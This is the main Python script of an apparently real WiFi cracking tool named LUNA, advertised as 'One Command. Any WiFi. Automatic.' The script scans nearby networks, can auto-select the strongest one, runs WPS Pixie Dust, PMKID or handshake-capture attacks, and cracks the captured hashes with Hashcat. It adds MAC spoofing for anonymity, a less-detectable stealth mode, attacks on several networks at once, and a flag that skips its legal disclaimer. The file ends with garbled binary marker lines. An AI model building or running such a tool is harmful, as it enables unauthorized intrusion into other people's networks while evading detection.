#!/usr/bin/env python3
"""
LUNA - Automated WiFi Penetration Testing Tool
Created by J0J0M0J0
For Authorized Security Testing Only
"""

import sys
import argparse
import time
from rich.console import Console
from rich.panel import Panel
from rich.table import Table
from core.scanner import WiFiScanner
from core.attack_selector import AttackSelector
from core.monitor_mode import MonitorMode
from utils.logger import Logger

console = Console()

ICON = """
              #####                    ****                     #####   
              #######                 ******                   ######             
          ####   ##########           ******             ##########  ###          
         #####           #######       ****        ########         #####        
         #####                #####             #####               #####        
           #####################  #   #####     # ######################         
                              ###   #########   ###                            
                       #######    ############      ######                       
                     ##########   #############    #########                     
                   ###########    #############    ###########                   
                 ######       ##  ############# ##         ######                 
               #####        #####  ###########  ####         #####               
             ****#        *******#  #########   #******         #****             
           ****         **+++***     ######      ***+++***        ****           
         ***          *++++*+  ***  *+++++++*  *** ++++++**          ***         
       **           *+++++    *+++  ++++++++   +++*    ++++++*          **       
                  +++++       +=+    +=====+    +=+      +++++*                  
                ++++         +=+     +=====+     +=+        ++++*                
              ++==          +=+      +=====+      +=+          ==++              
            ++=            ===       =----=        ===            ==+            
                           ==        =----=         ==              =++         
                          ==         =----=          ==                          
                         ==          =-::-=           ==                         
                         =            =::=             =                         
                        =             =::=              =                        
                       -              =..=               -                       
                      :               :.:                 :                       
                                      :::                                       
                                      :::                                        
                                      ---                                        
                                      |||
"""

BANNER = """
             _..-''''''-.._
           .'      🌙      '.
          /    *        *    \\
         ;        *    *      ;
         |     *        *     |
         ;   *      *         ;
          \\      *     *     /
           '.      *       .'
             '-..______..-'

    ██╗     ██╗   ██╗███╗   ██╗ █████╗ 
    ██║     ██║   ██║████╗  ██║██╔══██╗
    ██║     ██║   ██║██╔██╗ ██║███████║
    ██║     ██║   ██║██║╚██╗██║██╔══██║
    ███████╗╚██████╔╝██║ ╚████║██║  ██║
    ╚══════╝ ╚═════╝ ╚═╝  ╚═══╝╚═╝  ╚═╝
    Automated WiFi Penetration Testing
"""

def show_legal_warning():
    """Display legal warning and get user consent."""
    warning = """
⚠️  LEGAL WARNING ⚠️

LUNA is for AUTHORIZED SECURITY TESTING ONLY.

Unauthorized access to WiFi networks is ILLEGAL and may result in:
- Criminal prosecution
- Fines up to $250,000
- Imprisonment up to 10 years

By using LUNA, you agree that:
- You have WRITTEN AUTHORIZATION to test the target network
- You will use LUNA ONLY on networks you own or have permission to test
- You accept FULL RESPONSIBILITY for your actions

Type 'I AGREE' to continue (or 'exit' to quit):
"""
    console.print(Panel(warning, border_style="red", title="⚠️  LEGAL DISCLAIMER"))
    response = input().strip()
    
    if response != "I AGREE":
        console.print("[red]Exiting. You must agree to the terms to use LUNA.[/red]")
        sys.exit(0)

def display_banner():
    """Display LUNA banner."""
    console.print(f"[dim cyan]{ICON}[/dim cyan]")
    console.print(f"[bold cyan]{BANNER}[/bold cyan]")
    console.print("[bold white]made by J0J0M0J0[/bold white]")
    console.print("[dim]One Command. Any WiFi. Automatic.[/dim]\n")

def scan_networks(interface):
    """Scan for available WiFi networks."""
    console.print("[bold cyan]Scanning for networks...[/bold cyan]")
    
    scanner = WiFiScanner(interface)
    networks = scanner.scan(duration=10)
    
    if not networks:
        console.print("[red]No networks found. Make sure your wireless adapter is in monitor mode.[/red]")
        return None
    
    # Display networks in table
    table = Table(title="Available Networks")
    table.add_column("#", style="cyan")
    table.add_column("SSID", style="green")
    table.add_column("BSSID", style="yellow")
    table.add_column("CH", style="magenta")
    table.add_column("PWR", style="blue")
    table.add_column("ENC", style="red")
    table.add_column("CLIENTS", style="white")
    
    for idx, net in enumerate(networks, 1):
        table.add_row(
            str(idx),
            net['ssid'],
            net['bssid'],
            str(net['channel']),
            str(net['power']),
            net['encryption'],
            str(net['clients'])
        )
    
    console.print(table)
    return networks

def select_target(networks, auto=False):
    """Select target network."""
    if auto:
        # Auto-select strongest network
        target = max(networks, key=lambda x: x['power'])
        console.print(f"[green]Auto-selected: {target['ssid']} (Power: {target['power']} dBm)[/green]")
        return target
    
    # Manual selection
    while True:
        choice = input("\nSelect target (1-{}) or 'auto' for strongest: ".format(len(networks)))
        
        if choice.lower() == 'auto':
            return max(networks, key=lambda x: x['power'])
        
        try:
            idx = int(choice) - 1
            if 0 <= idx < len(networks):
                return networks[idx]
        except ValueError:
            pass
        
        console.print("[red]Invalid selection. Try again.[/red]")

def main():
    parser = argparse.ArgumentParser(description="LUNA - Automated WiFi Penetration Testing")
    parser.add_argument("--interface", "-i", help="Wireless interface (e.g., wlan0)")
    parser.add_argument("--target", "-t", help="Target SSID")
    parser.add_argument("--auto", action="store_true", help="Auto-select strongest network")
    parser.add_argument("--scan", action="store_true", help="Scan and select interactively")
    parser.add_argument("--no-warning", action="store_true", help="Skip legal warning (use with caution)")
    
    # Dark mode features
    parser.add_argument("--stealth", action="store_true", help="Stealth mode (slower, less detectable)")
    parser.add_argument("--aggressive", action="store_true", help="Aggressive mode (faster, more packets)")
    parser.add_argument("--spoof-mac", action="store_true", help="Randomize MAC address for anonymity")
    parser.add_argument("--hidden", action="store_true", help="Include hidden networks in scan")
    
    # Advanced features
    parser.add_argument("--multi", type=int, metavar="N", help="Attack top N networks (multi-target mode)")
    parser.add_argument("--mask", type=str, help="Password mask (e.g., 'Wifi?d?d?d?d')")
    parser.add_argument("--wordlist", type=str, help="Custom wordlist file path")
    parser.add_argument("--resume", type=str, metavar="SESSION_ID", help="Resume previous session")
    
    args = parser.parse_args()
    
    # Display banner
    display_banner()
    
    # Legal warning
    if not args.no_warning:
        show_legal_warning()
    
    # Check for root privileges
    if sys.platform.startswith('linux') and os.geteuid() != 0:
        console.print("[red]Error: LUNA requires root privileges. Run with sudo.[/red]")
        sys.exit(1)
    
    # Get wireless interface
    if not args.interface:
        console.print("[red]Error: Please specify wireless interface with --interface[/red]")
        console.print("[yellow]Example: sudo python3 luna.py --interface wlan0 --scan[/yellow]")
        sys.exit(1)
    
    interface = args.interface
    
    # Initialize logger
    logger = Logger()
    
    # MAC Spoofing (if requested)
    mac_spoofer = None
    if args.spoof_mac:
        from utils.mac_spoof import MACSpoofing
        console.print(f"[cyan]Randomizing MAC address...[/cyan]")
        mac_spoofer = MACSpoofing(interface)
        new_mac = mac_spoofer.randomize_mac()
        if new_mac:
            console.print(f"[green]✓ MAC changed to: {new_mac}[/green]")
        else:
            console.print("[yellow]⚠ MAC spoofing failed, continuing anyway[/yellow]")
    
    # Enable monitor mode
    console.print(f"[cyan]Enabling monitor mode on {interface}...[/cyan]")
    monitor = MonitorMode(interface)
    monitor_interface = monitor.enable()
    
    if not monitor_interface:
        console.print("[red]Failed to enable monitor mode.[/red]")
        sys.exit(1)
    
    console.print(f"[green]✓ Monitor mode enabled: {monitor_interface}[/green]\n")
    
    try:
        # Scan for networks
        networks = scan_networks(monitor_interface)
        
        if not networks:
            sys.exit(1)
        
        # Select target
        if args.target:
            # Find network by SSID
            target = next((n for n in networks if n['ssid'] == args.target), None)
            if not target:
                console.print(f"[red]Network '{args.target}' not found.[/red]")
                sys.exit(1)
        else:
            target = select_target(networks, auto=args.auto)
        
        # Display target info
        console.print("\n[bold]Target Selected:[/bold]")
        console.print(f"  SSID: [green]{target['ssid']}[/green]")
        console.print(f"  BSSID: [yellow]{target['bssid']}[/yellow]")
        console.print(f"  Channel: [magenta]{target['channel']}[/magenta]")
        console.print(f"  Encryption: [red]{target['encryption']}[/red]")
        console.print(f"  Clients: [white]{target['clients']}[/white]\n")
        
        # Select and execute attack
        selector = AttackSelector()
        attack_method = selector.select_best_attack(target)
        
        console.print(f"[bold cyan]Selected Attack: {attack_method}[/bold cyan]")
        console.print(f"[dim]{selector.get_attack_description(attack_method)}[/dim]\n")
        
        # Import attack modules
        from attacks.pmkid import PMKIDAttack
        from attacks.handshake import HandshakeAttack
        from attacks.wps_pixie import WPSPixieDust
        from wordlists.generator import WordlistGenerator
        from cracking.hashcat_wrapper import HashcatCracker
        
        hash_file = None
        password = None
        start_time = time.time()
        
        # Execute appropriate attack
        if attack_method == "WPS Pixie Dust":
            # Try WPS first (fastest)
            attack = WPSPixieDust(monitor_interface)
            password = attack.execute(target)
            
            # If WPS fails, fallback to PMKID
            if not password:
                console.print("\n[yellow]WPS attack failed. Falling back to PMKID attack...[/yellow]\n")
                attack_method = "PMKID Attack"
                attack = PMKIDAttack(monitor_interface)
                hash_file = attack.execute(target)
        
        elif attack_method == "PMKID Attack":
            attack = PMKIDAttack(monitor_interface)
            hash_file = attack.execute(target)
        
        elif attack_method == "Handshake Capture":
            attack = HandshakeAttack(monitor_interface)
            # Pass stealth/aggressive mode
            if args.stealth:
                console.print("[dim]🥷 Using stealth mode (slower, less detectable)[/dim]")
                attack.stealth_mode = True
            elif args.aggressive:
                console.print("[yellow]⚡ Using aggressive mode (faster, more packets)[/yellow]")
                attack.aggressive_mode = True
            hash_file = attack.execute(target)
        
        else:
            console.print(f"[yellow]{attack_method} not yet implemented[/yellow]")
            console.print("[yellow]Currently supported: WPS Pixie Dust, PMKID Attack, Handshake Capture[/yellow]")
            sys.exit(0)
        
        # If we got a hash file (and no password from WPS), crack it
        if hash_file and os.path.exists(hash_file) and not password:
            # Generate wordlist
            generator = WordlistGenerator()
            wordlist = generator.generate(target)
            
            # Crack with Hashcat
            cracker = HashcatCracker()
            password = cracker.crack(hash_file, wordlist)
            
            # Calculate duration
            duration = int(time.time() - start_time)
            
            if password:
                # Log success
                result_file = logger.log_success(
                    target['ssid'],
                    password,
                    attack_method,
                    duration
                )
                
                # Display results
                console.print("\n[bold green]═══════════════════════════════════════[/bold green]")
                console.print("[bold green]           SUCCESS!           [/bold green]")
                console.print("[bold green]═══════════════════════════════════════[/bold green]\n")
                console.print(f"  SSID: [cyan]{target['ssid']}[/cyan]")
                console.print(f"  Password: [green]{password}[/green]")
                console.print(f"  Method: [yellow]{attack_method}[/yellow]")
                console.print(f"  Time: [magenta]{duration} seconds[/magenta]")
                console.print(f"\n  Saved to: [blue]{result_file}[/blue]\n")
            else:
                console.print("\n[red]Failed to crack password[/red]")
                console.print("[yellow]Suggestions:[/yellow]")
                console.print("  - Try a different attack method")
                console.print("  - Use a larger wordlist (rockyou.txt)")
                console.print("  - Try brute-force with Hashcat rules\n")
            
            # Cleanup
            generator.cleanup()
            attack.cleanup()
        else:
            console.print("\n[red]Attack failed. No hash captured.[/red]")
        
    except KeyboardInterrupt:
        console.print("\n[yellow]Interrupted by user.[/yellow]")
    finally:
        # Disable monitor mode
        console.print(f"\n[cyan]Disabling monitor mode...[/cyan]")
        monitor.disable()
        console.print("[green]✓ Monitor mode disabled[/green]")
        
        # Restore MAC address
        if mac_spoofer:
            console.print("[cyan]Restoring original MAC address...[/cyan]")
            mac_spoofer.restore_mac()
            console.print("[green]✓ MAC address restored[/green]")

if __name__ == "__main__":
    import os
    main()
  --ARCHITECT_MARK_START--�]���l���.�K�,�G�q�;�aa�1@��x--ARCHITECT_MARK_END--    --ARCHITECT_MARK_START--�]���l���.�K�,�G�q�;�aa�1@��x--ARCHITECT_MARK_END--  